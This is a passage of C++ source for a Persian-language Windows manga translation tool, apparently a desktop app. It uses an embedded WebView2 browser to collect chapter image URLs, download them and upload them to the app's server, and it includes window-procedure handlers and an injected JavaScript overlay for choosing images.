    SendMessageW(g_btnFwd, WM_SETFONT, (WPARAM)g_fontBold, TRUE);
    SendMessageW(g_btnBack, WM_SETFONT, (WPARAM)g_fontBold, TRUE);
    SendMessageW(g_btnExtract, WM_SETFONT, (WPARAM)g_fontBold, TRUE);
    SendMessageW(g_lblStatus, WM_SETFONT, (WPARAM)g_font, TRUE);
    HWND brBtns[4] = {g_btnGo, g_btnFwd, g_btnBack, g_btnExtract};
    for (int i = 0; i < 4; i++) {
        if (brBtns[i] == NULL)
            continue;
        if (g_brBtnProc == NULL)
            g_brBtnProc = (WNDPROC)GetWindowLongPtrW(brBtns[i],
                                                     GWLP_WNDPROC);
        SetWindowLongPtrW(brBtns[i], GWLP_WNDPROC,
                          (LONG_PTR)MtBrBtnProc);
    }
    MtLog("br controls created");
}

static LRESULT BrWndProcInner(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
    switch (msg) {
    case WM_CREATE:
        MtBrCreateControls(hwnd);
        return 0;
    case WM_CLOSE:
        MtResetRecordUi();
        g_recNet.clear();
        g_recNetSeen.clear();
        g_foundStore.clear();
        g_foundSeen.clear();
        g_domOrder.clear();
        g_selUrls.clear();
        MtHideBrowser();
        return 0;
    case WM_COMMAND: {
        int id = LOWORD(wp);
        int code = HIWORD(wp);
        if (code == 0) {
            if (id == ID_BTN_GO) {
                OnGo();
                return 0;
            }
            if (id == ID_BTN_BACK) {
                if (g_webBr != NULL)
                    g_webBr->GoBack();
                return 0;
            }
            if (id == ID_BTN_FWD) {
                if (g_webBr != NULL)
                    g_webBr->GoForward();
                return 0;
            }
            if (id == ID_BTN_EXTRACT) {
                MtOnExtractBtn();
                return 0;
            }
        }
        break;
    }
    case WM_CTLCOLOREDIT:
    case WM_CTLCOLORSTATIC:
    case WM_CTLCOLORBTN:
        return MtOnCtlColor(hwnd, msg, wp, lp);
    case WM_DRAWITEM:
        return MtOnDrawItem(wp, lp);
    case WM_MOVE:
        if (g_brCtl != NULL)
            g_brCtl->NotifyParentWindowPositionChanged();
        return 0;
    case WM_SIZE:
        if (!g_inBrShow)
            LayoutBrowser();
        return 0;
    case WM_GETMINMAXINFO: {
        MINMAXINFO *mmi = (MINMAXINFO *)lp;
        if (mmi != NULL) {
            mmi->ptMinTrackSize.x = 480;
            mmi->ptMinTrackSize.y = 360;
        }
        return 0;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hwnd, &ps);
        RECT rc;
        GetClientRect(hwnd, &rc);
        HBRUSH bb = CreateSolidBrush(CLR_BRBAR);
        RECT barRc = {0, 0, rc.right, BR_BAR_H};
        FillRect(hdc, &barRc, bb);
        DeleteObject(bb);
        HPEN bp = CreatePen(PS_SOLID, 1, CLR_BRBRD);
        HGDIOBJ obp = SelectObject(hdc, bp);
        MoveToEx(hdc, 0, BR_BAR_H, NULL);
        LineTo(hdc, rc.right, BR_BAR_H);
        SelectObject(hdc, obp);
        DeleteObject(bp);
        FillRect(hdc, &ps.rcPaint, g_barBrush);
        if (g_urlRing.right > g_urlRing.left) {
            HPEN pen = CreatePen(PS_SOLID, 1, CLR_URLBR);
            HGDIOBJ ob = SelectObject(hdc, pen);
            HGDIOBJ obb = SelectObject(hdc, GetStockObject(NULL_BRUSH));
            int rr = (g_urlRing.bottom - g_urlRing.top) / 2;
            if (rr < 8)
                rr = 8;
            RoundRect(hdc, g_urlRing.left - 1, g_urlRing.top - 1,
                      g_urlRing.right + 1, g_urlRing.bottom + 1,
                      rr * 2, rr * 2);
            SelectObject(hdc, ob);
            SelectObject(hdc, obb);
            DeleteObject(pen);
        }
        if (g_progress > 0 && rc.right > 0) {
            RECT pr = {0, BR_BAR_H + 1,
                       (rc.right * g_progress) / 100,
                       BR_BAR_H + 1 + PROG_H};
            HBRUSH b = CreateSolidBrush(CLR_EXTR);
            FillRect(hdc, &pr, b);
            DeleteObject(b);
        }
        EndPaint(hwnd, &ps);
        return 0;
    }
    case WM_DESTROY:
        return 0;
    default:
        return DefWindowProcW(hwnd, msg, wp, lp);
    }
    return DefWindowProcW(hwnd, msg, wp, lp);
}

static LRESULT CALLBACK BrWndProc(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
#if MT_HAS_SEH
    __try {
        return BrWndProcInner(hwnd, msg, wp, lp);
    } __except (MtSehLog("brWnd", GetExceptionInformation())) {
        return 0;
    }
#else
    return BrWndProcInner(hwnd, msg, wp, lp);
#endif
}

static LRESULT WndProcInner(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
    switch (msg) {
    case WM_APP_CREATCTL: {
        if (g_env != NULL && g_webApp == NULL && g_appCtl == NULL) {
            MtLog("creating app controller (on main window)");
            HRESULT hr = g_env->CreateCoreWebView2Controller(hwnd, &g_ctlApp);
            MtLogHr("create ctl(app)", hr);
            if (FAILED(hr)) {
                g_failMode = TRUE;
                LayoutApp();
            }
        }
        return 0;
    }
    case WM_APP_BRREADY: {
        if (g_brPending) {
            char bb[160];
            g_brPending = FALSE;
            sprintf(bb,
                    "BRREADY: webBr=%p brCtl=%p hwndBr=%p tgtLen=%u",
                    (void *)g_webBr, (void *)g_brCtl, (void *)g_hwndBr,
                    (unsigned)g_brTarget.size());
            MtLog(bb);
            MtShowBrowser();
            if (g_aisLoginPending) {
                g_aisLoginPending = FALSE;
                g_brTarget.clear();
                if (g_webBr != NULL) {
                    MtLog("BRREADY: navigate ais login");
                    g_webBr->Navigate(MT_AIS_URL);
                }
            }
            if (g_webBr != NULL && !g_brTarget.empty()) {
                MtLog("BRREADY: navigate target");
                g_webBr->Navigate(MtFixSiteUrl(g_brTarget).c_str());
                g_brTarget.clear();
            }
            LayoutBrowser();
            MtLog("BRREADY: done");
        }
        return 0;
    }
    case WM_APP_MENU_SHOW: {
        if (!g_selUrls.empty() && g_lblStatus != NULL)
            SetWindowTextW(g_lblStatus,
                (std::to_wstring(g_selUrls.size())
                 + L" \u0639\u06A9\u0633 \u0627\u0646\u062A\u062E\u0627\u0628"
                   L" \u0634\u062F").c_str());
        MtShowExtractMenu();
        return 0;
    }
    case WM_APP_DO_EXTRACT: {
        int choice = (int)wp;
        MtCloseExtractMenu();
        if (!g_selUrls.empty()) {
            if (g_selUrls.size() == 1 && MtIsMangaPlusUrl(g_selUrls[0]))
                choice = 1;
            else if (choice == 1) {
                for (size_t bi = 0; bi < g_selUrls.size(); bi++) {
                    if (_wcsnicmp(g_selUrls[bi].c_str(), L"blob:", 5) == 0) {
                        choice = 2;
                        break;
                    }
                }
            }
            if (choice == 1)
                MtFillFieldAndClose(g_selUrls);
            else
                MtStartDownload(g_selUrls);
        } else if (g_webBr != NULL) {
            if (choice == 1)
                g_webBr->ExecuteScript(MT_COLLECT_JS, &g_execExtract);
            else
                g_webBr->ExecuteScript(MT_COLLECT_JS, &g_execDlList);
        }
        return 0;
    }
    case WM_APP_FILL_DONE: {
        MtHideBrowser();
        if (wp == 1 && g_fillCount > 0) {
            wchar_t mb[96];
            swprintf(mb, 96,
                L"%d \u0644\u06CC\u0646\u06A9 \u0639\u06A9\u0633 \u062F\u0631"
                L" \u0641\u06CC\u0644\u062F\u0650 \u0648\u0631\u0648\u062F\u06CC"
                L" \u0646\u0634\u0633\u062A \u2014 \u00AB\u0634\u0631\u0648\u0639"
                L" \u062A\u0631\u062C\u0645\u0647\u00BB \u0631\u0627 \u0628\u0632\u0646",
                g_fillCount);
            MessageBoxW(g_hwnd, mb,
                L"\u0645\u0627\u0646\u06AF\u0627 \u06A9\u0644\u0648\u062F",
                MB_OK | MB_ICONINFORMATION | MB_RTLREADING | MB_RIGHT);
        }
        return 0;
    }
    case WM_APP_NAV_FILL: {
        if (g_webApp != NULL && !g_fillUrl.empty())
            g_webApp->Navigate(g_fillUrl.c_str());
        return 0;
    }
    case WM_APP_DL_STEP: {
        int slot = (int)wp;
        if (slot >= 0 && slot < 3 && g_webBr != NULL
                && g_dlNext < g_dlUrls.size()) {
            g_dlSlotIdx[slot] = (int)g_dlNext;
            g_webBr->ExecuteScript(
                MtDlOneJs((int)g_dlNext, slot,
                          MtJsQuote(g_dlUrls[g_dlNext])).c_str(),
                &g_execNoop);
            g_dlNext++;
        }
        return 0;
    }
    case WM_APP_UP_START: {
        if (g_dlOk > 0 && g_webApp != NULL) {
            g_upPolls = 0;
            g_upFired = 0;
            g_upNextIdx = 0;
            g_upFinishing = FALSE;
            g_webApp->ExecuteScript(
                L"(function(){try{window.__mtUp={ok:0,paths:[]}}"
                L"catch(e){}})()",
                &g_execNoop);
            SetWindowTextW(g_lblStatus,
                L"\u2B06 \u062F\u0631 \u062D\u0627\u0644\u0650 "
                L"\u0622\u067E\u0644\u0648\u062F \u0628\u0647 "
                L"\u0633\u0631\u0648\u0631\u2026");
            MtFireUploadBatch();
            SetTimer(g_hwnd, TIMER_UP_POLL, 400, NULL);
        }
        return 0;
    }
    case WM_APP_UP_POLL: {
        int ok = (int)wp;
        if (g_webApp == NULL || g_upFinishing)
            return 0;
        if (ok >= g_dlOk || g_upPolls >= 1500) {
            g_upFinishing = TRUE;
            KillTimer(g_hwnd, TIMER_UP_POLL);
            PostMessage(g_hwnd, WM_APP_UP_FINISH, 0, 0);
        } else {
            if (g_upFired - ok < 4 && g_upFired < g_dlOk)
                MtFireUploadBatch();
        }
        return 0;
    }
    case WM_APP_UP_FINISH: {
        KillTimer(g_hwnd, TIMER_UP_POLL);
        if (g_webApp != NULL)
            g_webApp->ExecuteScript(MT_UP_FILL_JS, &g_execNoop);
        MtResetRecordUi();
        MtHideBrowser();
        return 0;
    }
    case WM_APP_DL_FAIL: {
        MessageBoxW(g_hwnd,
            L"\u0647\u06CC\u0686 \u0639\u06A9\u0633\u06CC \u062F\u0627"
            L"\u0646\u0644\u0648\u062F \u0646\u0634\u062F",
            L"\u0645\u0627\u0646\u06AF\u0627 \u06A9\u0644\u0648\u062F",
            MB_OK | MB_ICONINFORMATION | MB_RTLREADING | MB_RIGHT);
        MtResetRecordUi();
        MtHideBrowser();
        return 0;
    }
    case WM_APP_DL_EMPTY: {
        MessageBoxW(g_hwnd,
            L"\u0639\u06A9\u0633\u06CC \u067E\u06CC\u062F\u0627 \u0646\u0634\u062F \u2014 "
            L"\u0627\u0648\u0644 \u0641\u0635\u0644 \u0631\u0627 \u0628\u0627\u0632 \u06A9\u0646 "
            L"\u0648 \u062A\u0627 \u0622\u062E\u0631\u0650 \u0635\u0641\u062D\u0647 "
            L"\u0627\u0633\u06A9\u0631\u0648\u0644 \u06A9\u0646",
            L"\u0645\u0627\u0646\u06AF\u0627 \u06A9\u0644\u0648\u062F",
            MB_OK | MB_ICONINFORMATION | MB_RTLREADING | MB_RIGHT);
        return 0;
    }
    case WM_APP_SHOW_FOLDERS: {
        MtShowFolderOverlay();
        return 0;
    }
    case WM_APP_AIS_REPLY: {
        std::wstring b64;
        EnterCriticalSection(&g_aisCs);
        b64 = g_aisReplyB64;
        g_aisReplyB64.clear();
        LeaveCriticalSection(&g_aisCs);
        if (b64.empty())
            MtAisSendCookies();
        else
            MtAisCloudReply(b64);
        return 0;
    }
    case WM_COMMAND: {
        int id = LOWORD(wp);
        int code = HIWORD(wp);
        if (code == 0) {
            if (id == ID_BTN_GLOBE) {
                if (g_readerMode) {
                    if (g_webApp != NULL)
                        g_webApp->ExecuteScript(MT_READER_REFRESH_JS,
                                                &g_execNoop);
                } else {
                    MtOpenBrowserUi();
                }
                return 0;
            }
            if (id == ID_BTN_WV2DL) {
                MtLog("open WebView2 download page");
                ShellExecuteW(NULL, L"open",
                    L"https://developer.microsoft.com/microsoft-edge/webview2/",
                    NULL, NULL, SW_SHOWNORMAL);
                return 0;
            }
            if (id == ID_BTN_SYSBR) {
                ShellExecuteW(NULL, L"open", APP_URL,
                              NULL, NULL, SW_SHOWNORMAL);
                return 0;
            }
            if (id == ID_BTN_RETRY) {
                MtLog("retry pressed");
                g_failMode = FALSE;
                LayoutApp();
                TryStartEnv();
                return 0;
            }
        }
        break;
    }
    case WM_CTLCOLOREDIT:
    case WM_CTLCOLORSTATIC:
    case WM_CTLCOLORBTN:
        return MtOnCtlColor(hwnd, msg, wp, lp);
    case WM_DRAWITEM:
        return MtOnDrawItem(wp, lp);
    case WM_TIMER: {
        if (wp == TIMER_PROGRESS) {
            if (g_loading) {
                g_progress += (g_progress < 70) ? 5
                             : (g_progress < 90) ? 3 : 1;
                if (g_progress > 96)
                    g_progress = 96;
            } else if (g_doneTicks > 0) {
                g_doneTicks--;
                if (g_doneTicks == 0) {
                    g_progress = 0;
                    KillTimer(hwnd, TIMER_PROGRESS);
                }
            } else {
                g_progress = 0;
                KillTimer(hwnd, TIMER_PROGRESS);
            }
            if (g_hwndBr != NULL && IsWindowVisible(g_hwndBr))
                InvalidateRect(g_hwndBr, NULL, FALSE);
            return 0;
        }
        if (wp == TIMER_RECOUNT) {
            if (!g_failMode && g_btnGlobe != NULL && g_webApp != NULL) {
                SetWindowPos(g_btnGlobe, HWND_TOP, 0, 0, 0, 0,
                             SWP_NOMOVE | SWP_NOSIZE | SWP_NOACTIVATE);
            }
            if (g_webBr != NULL && g_hwndBr != NULL
                    && IsWindowVisible(g_hwndBr)) {
                if (g_recording && g_lblStatus != NULL) {
                    int n = MtRecCount();
                    if (n != g_netShown) {
                        g_netShown = n;
                        SetWindowTextW(g_lblStatus,
                            (L"\u25CF " + std::to_wstring(n)
                             + L" \u0639\u06A9\u0633 \u0636\u0628\u0637"
                               L" \u0634\u062F").c_str());
                    }
                }
                if (!g_loading)
                    Wv2Recount();
            }
            return 0;
        }
        if (wp == TIMER_SMOKE_BR) {
            KillTimer(hwnd, TIMER_SMOKE_BR);
            MtLog("smoke: auto globe click — opening browser window");
            MtOpenBrowserUi();
            return 0;
        }
        if (wp == TIMER_READER) {
            if (!g_failMode && g_webApp != NULL)
                g_webApp->ExecuteScript(MT_READER_WATCH_JS,
                                        &g_execReaderWatch);
            return 0;
        }
        if (wp == TIMER_UP_POLL) {
            if (g_webApp != NULL && g_dlOk > 0 && !g_upFinishing)
                g_webApp->ExecuteScript(MtUpPollJs(g_dlOk).c_str(),
                                        &g_execUpPoll);
            else
                KillTimer(hwnd, TIMER_UP_POLL);
            return 0;
        }
        break;
    }
    case WM_MOVE:
        if (g_appCtl != NULL)
            g_appCtl->NotifyParentWindowPositionChanged();
        return 0;
    case WM_SIZE:
        LayoutApp();
        return 0;
    case WM_GETMINMAXINFO: {
        MINMAXINFO *mmi = (MINMAXINFO *)lp;
        if (mmi != NULL) {
            mmi->ptMinTrackSize.x = 520;
            mmi->ptMinTrackSize.y = 380;
        }
        return 0;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hwnd, &ps);
        RECT rc;
        GetClientRect(hwnd, &rc);
        FillRect(hdc, &rc, g_barBrush);
        EndPaint(hwnd, &ps);
        return 0;
    }
    case WM_DESTROY:
        KillTimer(hwnd, TIMER_PROGRESS);
        KillTimer(hwnd, TIMER_RECOUNT);
        KillTimer(hwnd, TIMER_READER);
        KillTimer(hwnd, TIMER_UP_POLL);
        if (g_hwndBr != NULL) {
            DestroyWindow(g_hwndBr);
            g_hwndBr = NULL;
        }
        PostQuitMessage(0);
        return 0;
    default:
        return DefWindowProcW(hwnd, msg, wp, lp);
    }
    return DefWindowProcW(hwnd, msg, wp, lp);
}

static LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
#if MT_HAS_SEH
    __try {
        return WndProcInner(hwnd, msg, wp, lp);
    } __except (MtSehLog("mainWnd", GetExceptionInformation())) {
        return 0;
    }
#else
    return WndProcInner(hwnd, msg, wp, lp);
#endif
}

static BOOL MtIsMangaPlusUrl(const std::wstring &u) {
    std::wstring s;
    s.reserve(u.size());
    for (size_t i = 0; i < u.size(); i++) {
        WCHAR c = u[i];
        if (c >= L'A' && c <= L'Z')
            c = c - L'A' + L'a';
        s += c;
    }
    size_t p = s.find(L"://");
    if (p == std::wstring::npos)
        return FALSE;
    std::wstring rest = s.substr(p + 3);
    size_t cut = rest.find(L'/');
    std::wstring host = (cut == std::wstring::npos)
        ? rest : rest.substr(0, cut);
    if (host != L"mangaplus.shueisha.co.jp"
            && host != L"www.mangaplus.shueisha.co.jp")
        return FALSE;
    return rest.compare(0, 8, L"/viewer/") == 0;
}

static void MtFireUploadBatch(void) {
    if (g_webApp == NULL)
        return;
    int firedNow = 0;
    while (g_upFired < g_dlOk && firedNow < 4) {
        while (g_upNextIdx < (int)g_dlData.size()
                && g_dlData[g_upNextIdx].empty())
            g_upNextIdx++;
        if (g_upNextIdx >= (int)g_dlData.size())
            break;
        g_webApp->ExecuteScript(
            MtUpOneJs(g_upFired,
                      MtJsQuote(g_dlData[g_upNextIdx])).c_str(),
            &g_execNoop);
        g_upFired++;
        g_upNextIdx++;
        firedNow++;
    }
}

static void MtFillFieldAndClose(const std::vector<std::wstring> &links) {
    std::wstring payload;
    for (size_t i = 0; i < links.size(); i++) {
        if (i)
            payload += L'\n';
        payload += links[i];
    }
    g_fillCount = (int)links.size();
    g_fillUrl = std::wstring(APP_URL) + L"#imgs="
                + MtWideFromAscii(MtUrlEncode(payload));
    if (g_webApp != NULL) {
        std::wstring js = L"(function(){try{if(window.__mtFillLinks){"
                          L"window.__mtFillLinks(" + MtJsQuote(payload) + L");"
                          L"return 1}return 0}"
                          L"catch(e){return 0}})()";
        g_webApp->ExecuteScript(js.c_str(), &g_execFill);
    }
    MtResetRecordUi();
}

static void MtResetRecordUi(void) {
    g_recording = FALSE;
    g_netShown = -1;
    if (g_btnExtract != NULL)
        SetWindowTextW(g_btnExtract,
            L"\u25B6 \u0634\u0631\u0648\u0639 \u0636\u0628\u0637");
}

static void MtOnExtractBtn(void) {
    MtCloseExtractMenu();
    if (g_webBr == NULL || g_btnExtract == NULL)
        return;
    if (!g_recording) {
        g_recording = TRUE;
        g_recNet.clear();
        g_recNetSeen.clear();
        g_foundStore.clear();
        g_foundSeen.clear();
        g_domOrder.clear();
        g_selUrls.clear();
        g_netShown = -1;
        SetWindowTextW(g_btnExtract, L"\U0001F5BC \u0627\u0633\u062A\u062E\u0631\u0627\u062C");
        if (g_lblStatus != NULL)
            SetWindowTextW(g_lblStatus, L"\u062F\u0631 \u062D\u0627\u0644 \u0636\u0628\u0637\u2026 \u0635\u0641\u062D\u0647 \u0641\u0635\u0644 \u0631\u0627 \u0648\u0631\u0642 \u0628\u0632\u0646");
        MtLog("recording started");
        g_webBr->AddScriptToExecuteOnDocumentCreated(MT_NET_HOOK_JS,
                                                      &g_noopScript);
        g_webBr->Reload();
        return;
    }
    if (g_lblStatus != NULL)
        SetWindowTextW(g_lblStatus, L"\u2026 \u062F\u0631 \u062D\u0627\u0644 \u0622\u0645\u0627\u062F\u0647\u200C\u0633\u0627\u0632\u06CC");
    if (MtIsMangaPlusUrl(g_lastSite)) {
        std::vector<std::wstring> one;
        one.push_back(g_lastSite);
        g_selUrls = one;
        if (g_lblStatus != NULL)
            SetWindowTextW(g_lblStatus,
                L"\u0641\u0635\u0644\u0650 \u0645\u0627\u0646\u06AF\u0627\u067E\u0644\u0627\u0633 \u2014 "
                L"\u0631\u0648\u0634\u0650 \u0627\u0633\u062A\u062E\u0631\u0627\u062C "
                L"\u0631\u0627 \u0627\u0646\u062A\u062E\u0627\u0628 \u06A9\u0646");
        PostMessage(g_hwnd, WM_APP_MENU_SHOW, 0, 0);
        return;
    }
    g_webBr->ExecuteScript(MT_COLLECT_JS, &g_execCollectStore);
}

static const wchar_t *MT_FOLDER_OVERLAY_JS =
L"(function(){"
L"try{"
L"var URLS=__MT_URLS__;"
L"var old=document.getElementById('mtFoldOv');"
L"if(old&&old.parentNode)old.parentNode.removeChild(old);"
L"function folderOf(u){"
L"if(String(u).indexOf('blob:')===0)return 'blob:';"
L"try{var a=document.createElement('a');a.href=u;"
L"var p=a.pathname||'/';var c=p.lastIndexOf('/');"
L"p=c>=0?p.slice(0,c+1):'/';"
L"return a.protocol+'//'+a.hostname+p;"
L"}catch(e){return String(u).split('#')[0].split('?')[0]}}"
L"function shortF(f){"
L"if(f==='blob:')return '\u062F\u0631\u0648\u0646 \u0635\u0641\u062D\u0647 (\u0631\u0645\u0632\u06AF\u0634\u0627\u06CC\u06CC\u200C\u0634\u062F\u0647)';"
L"f=String(f).replace(/^https?:\\/\\//,'');"
L"if(f.length>46)f=f.slice(0,20)+'\u2026'+f.slice(-24);"
L"return f}"
L"var folders={},order=[],rank={};"
L"for(var i=0;i<URLS.length;i++){"
L"rank[URLS[i]]=i+1;"
L"var f=folderOf(URLS[i]);"
L"if(!folders[f]){folders[f]=[];order.push(f)}"
L"folders[f].push(URLS[i])}"
L"order.sort(function(a,b){return folders[b].length-folders[a].length});"
L"var picks={};"
L"for(var j=0;j<order.length;j++)picks[order[j]]={};"
L"function addAll(fk){var a=folders[fk];"
L"for(var k=0;k<a.length;k++)picks[fk][a[k]]=1}"
L"var anyDef=false;"
L"for(var j2=0;j2<order.length;j2++){"
L"if(folders[order[j2]].length>=2){addAll(order[j2]);anyDef=true}}"
L"if(!anyDef&&order.length)addAll(order[0]);"
L"function mk(t){return document.createElement(t)}"
L"function imgSafe(u){return String(u).split(String.fromCharCode(39)).join('%27').split('\"').join('%22')}"
L"function showFull(u){"
L"var old=document.getElementById('mtFullOv');"
L"if(old&&old.parentNode)old.parentNode.removeChild(old);"
L"var fv=mk('div');fv.id='mtFullOv';"
L"fv.style.position='fixed';fv.style.top='0';fv.style.left='0';"
L"fv.style.right='0';fv.style.bottom='0';"
L"fv.style.zIndex='2147483647';"
L"fv.style.background='rgba(4,6,10,.96)';"
L"fv.style.display='flex';fv.style.alignItems='center';"
L"fv.style.justifyContent='center';"
L"var wrap=mk('div');"
L"wrap.style.position='relative';wrap.style.maxWidth='96vw';"
L"wrap.style.maxHeight='92vh';wrap.style.display='flex';"
L"wrap.style.alignItems='center';wrap.style.justifyContent='center';"
L"var im=mk('img');"
L"im.style.maxWidth='96vw';im.style.maxHeight='92vh';"
L"im.style.objectFit='contain';"
L"im.style.borderRadius='10px';"
L"im.style.boxShadow='0 24px 70px rgba(0,0,0,.85)';"
L"im.style.background='#10141c';"
L"var ld=mk('div');"
L"ld.textContent='\u2026 \u062F\u0631 \u062D\u0627\u0644 \u0628\u0627\u0631\u06AF\u0630\u0627\u0631\u06CC';"
L"ld.style.position='absolute';ld.style.top='10px';"
L"ld.style.left='0';ld.style.right='0';ld.style.textAlign='center';"
L"ld.style.color='#8a93a8';ld.style.fontSize='12.5px';"
L"var errm=mk('div');"
L"errm.style.display='none';errm.style.color='#ffb4ad';"
L"errm.style.fontSize='12.5px';errm.style.textAlign='center';"
L"errm.style.maxWidth='82vw';errm.style.padding='10px';"
L"errm.style.direction='rtl';"
L"var x=mk('button');x.type='button';x.textContent='\u2715';"
L"x.style.position='fixed';x.style.top='14px';x.style.left='14px';"
L"x.style.width='42px';x.style.height='42px';"
L"x.style.borderRadius='12px';x.style.border='1px solid #2a3242';"
L"x.style.background='rgba(23,27,36,.92)';x.style.color='#e7ebf3';"
L"x.style.fontSize='17px';x.style.fontWeight='700';"
L"x.style.cursor='pointer';x.style.fontFamily='Tahoma,Arial,sans-serif';"
L"var tip=mk('div');"
L"tip.textContent='\u0628\u0631\u0627\u06CC \u0628\u0633\u062A\u0646 \u0627\u06CC\u0646\u062C\u0627 \u06A9\u0644\u06CC\u06A9 \u06A9\u0646';"
L"tip.style.position='fixed';tip.style.bottom='12px';"
L"tip.style.left='0';tip.style.right='0';"
L"tip.style.textAlign='center';tip.style.color='#8a93a8';"
L"tip.style.fontSize='11.5px';tip.style.zIndex='2147483647';"
L"tip.style.fontFamily='Tahoma,Arial,sans-serif';"
L"var bornAt=Date.now();var stg=0;"
L"function closeFv(){try{if(fv.parentNode)fv.parentNode.removeChild(fv)}catch(e){}}"
L"function failMsg(){ld.style.display='none';"
L"try{im.style.display='none'}catch(e){}"
L"errm.textContent='\u062A\u0635\u0648\u06CC\u0631 \u0628\u0627\u0631\u06AF\u0630\u0627\u0631\u06CC \u0646\u0634\u062F \u2014 \u0633\u0627\u06CC\u062A \u0627\u062C\u0627\u0632\u0647\u0654 \u0646\u0645\u0627\u06CC\u0634 \u0645\u0633\u062A\u0642\u06CC\u0645 \u0646\u0645\u06CC\u062F\u0647\u062F';"
L"errm.style.display=''}"
L"im.onload=function(){ld.style.display='none';errm.style.display='none'};"
    L"im.onerror=function(){"
    L"stg++;"
    L"if(stg===1&&String(u).indexOf('blob:')===0){"
    L"try{var mb=window.__MT_BLOBS&&window.__MT_BLOBS[String(u).split('#')[0]];"
    L"if(mb&&mb!==1){"
    L"var px=(window.__mtFixBlob?window.__mtFixBlob(mb):Promise.resolve(mb));"
    L"px.then(function(fb){var f=new FileReader();f.onload=function(){im.src=String(f.result||'')};f.onerror=failMsg;f.readAsDataURL(fb||mb)});return}}catch(e){}}"
    L"if(stg===1){"
    L"ld.textContent='\u2026 \u062A\u0644\u0627\u0634 \u0645\u062C\u062F\u062F';"
    L"try{im.referrerPolicy='no-referrer'}catch(e){}"
    L"try{im.src=String(u)}catch(e){failMsg()}"
    L"return}"
    L"if(stg===2){"
    L"ld.textContent='\u2026 \u062A\u0644\u0627\u0634 \u0645\u062C\u062F\u062F';"
    L"try{"
    L"fetch(String(u),{credentials:'include'}).then(function(r){"
    L"return r.ok?r.blob():null}).then(function(b){"
    L"if(!b)throw 0;"
    L"var ur=URL.createObjectURL(b);"
    L"im.onload=function(){ld.style.display='none';"
    L"try{URL.revokeObjectURL(ur)}catch(e){}};"
    L"im.onerror=failMsg;"
    L"im.src=ur}).catch(failMsg)"
    L"}catch(e){failMsg()}"
    L"return}"
    L"failMsg()};"
    L"fv.onclick=function(){"
    L"if(Date.now()-bornAt<350)return;"
    L"closeFv()};"
    L"x.onclick=function(ev){ev.stopPropagation();closeFv()};"
    L"im.onclick=function(ev){ev.stopPropagation()};"
    L"wrap.appendChild(im);wrap.appendChild(ld);wrap.appendChild(errm);"
    L"fv.appendChild(wrap);fv.appendChild(x);fv.appendChild(tip);"
    L"(document.body||document.documentElement).appendChild(fv);"
    L"var initMb=null;try{if(String(u).indexOf('blob:')===0){var mb0=window.__MT_BLOBS&&window.__MT_BLOBS[String(u).split('#')[0]];if(mb0&&mb0!==1)initMb=mb0}}catch(e){}"
    L"if(initMb){try{var px0=(window.__mtFixBlob?window.__mtFixBlob(initMb):Promise.resolve(initMb));px0.then(function(fb){var f=new FileReader();f.onload=function(){im.src=String(f.result||'')};f.onerror=function(){im.src=String(u)};f.readAsDataURL(fb||initMb)})}catch(e){im.src=String(u)}}else{im.src=String(u)}}"
L"function armHold(el,u){"
L"var ht=null;"
L"function kill(){if(ht){clearTimeout(ht);ht=null}}"
L"function fire(){kill();"
L"try{el.__held=1}catch(e){}"
L"showFull(u)}"
L"function down(){kill();ht=setTimeout(fire,320)}"
L"try{"
L"el.style.webkitUserSelect='none';el.style.userSelect='none';"
L"el.style.webkitTouchCallout='none';"
L"try{el.style.touchAction='pan-y'}catch(e2){}"
L"el.addEventListener('pointerdown',function(ev){"
L"try{if(ev.button!=null&&ev.button!==0)return}catch(e){}"
L"try{ev.stopPropagation()}catch(e){}"
L"down()});"
L"if(!window.PointerEvent){"
L"el.addEventListener('mousedown',function(ev){"
L"try{if(ev.button!==0)return}catch(e){}"
L"down()});"
L"el.addEventListener('touchstart',function(){down()},{passive:true})}"
L"var ks=['pointerup','pointerleave','pointercancel','mouseup','mouseleave','touchend','touchcancel'];"
L"for(var k=0;k<ks.length;k++)el.addEventListener(ks[k],kill);"
L"el.addEventListener('contextmenu',function(ev){"
L"try{ev.preventDefault()}catch(e){}"
L"try{ev.stopPropagation()}catch(e){}"
L"fire()});"
L"el.addEventListener('dragstart',function(ev){"
L"try{ev.preventDefault()}catch(e){}});"
L"}catch(e){}}"
L"function thumb(el,u){try{"
L"el.style.position='relative';el.style.overflow='hidden';"
L"var tim=mk('img');tim.loading='lazy';tim.decoding='async';"
L"tim.style.position='absolute';tim.style.top='0';tim.style.left='0';"
L"tim.style.width='100%';tim.style.height='100%';"
L"tim.style.objectFit='cover';tim.style.borderRadius='10px';"
L"tim.style.background='#232b3b';tim.style.display='block';"
    L"tim.onerror=function(){try{"
    L"if(String(u).indexOf('blob:')===0&&!tim.__m){tim.__m=1;"
    L"var mb=window.__MT_BLOBS&&window.__MT_BLOBS[String(u).split('#')[0]];"
    L"if(mb&&mb!==1){var px=(window.__mtFixBlob?window.__mtFixBlob(mb):Promise.resolve(mb));"
    L"px.then(function(fb){var f=new FileReader();f.onload=function(){tim.src=String(f.result||'')};f.readAsDataURL(fb||mb)});return}}"
    L"if(!tim.__r){tim.__r=1;tim.referrerPolicy='no-referrer';tim.src=u}"
    L"}catch(e){}};"
    L"try{if(String(u).indexOf('blob:')===0&&window.__MT_BLOBS&&window.__MT_BLOBS[String(u).split('#')[0]]&&window.__MT_BLOBS[String(u).split('#')[0]]!==1){"
    L"var mbT=window.__MT_BLOBS[String(u).split('#')[0]];"
    L"var pxT=(window.__mtFixBlob?window.__mtFixBlob(mbT):Promise.resolve(mbT));"
    L"pxT.then(function(fb){var f=new FileReader();f.onload=function(){tim.src=String(f.result||'')};f.onerror=function(){tim.src=String(u)};f.readAsDataURL(fb||mbT)})"
    L"}else{tim.src=String(u)}}catch(e){}"
L"el.appendChild(tim)}catch(e){}}"
L"var ov=mk('div');ov.id='mtFoldOv';"
L"ov.style.position='fixed';ov.style.top='0';ov.style.left='0';"
L"ov.style.right='0';ov.style.bottom='0';"
L"ov.style.zIndex='2147483645';"
L"ov.style.background='rgba(0,0,0,.55)';"
L"ov.style.fontFamily='Tahoma,Arial,sans-serif';"
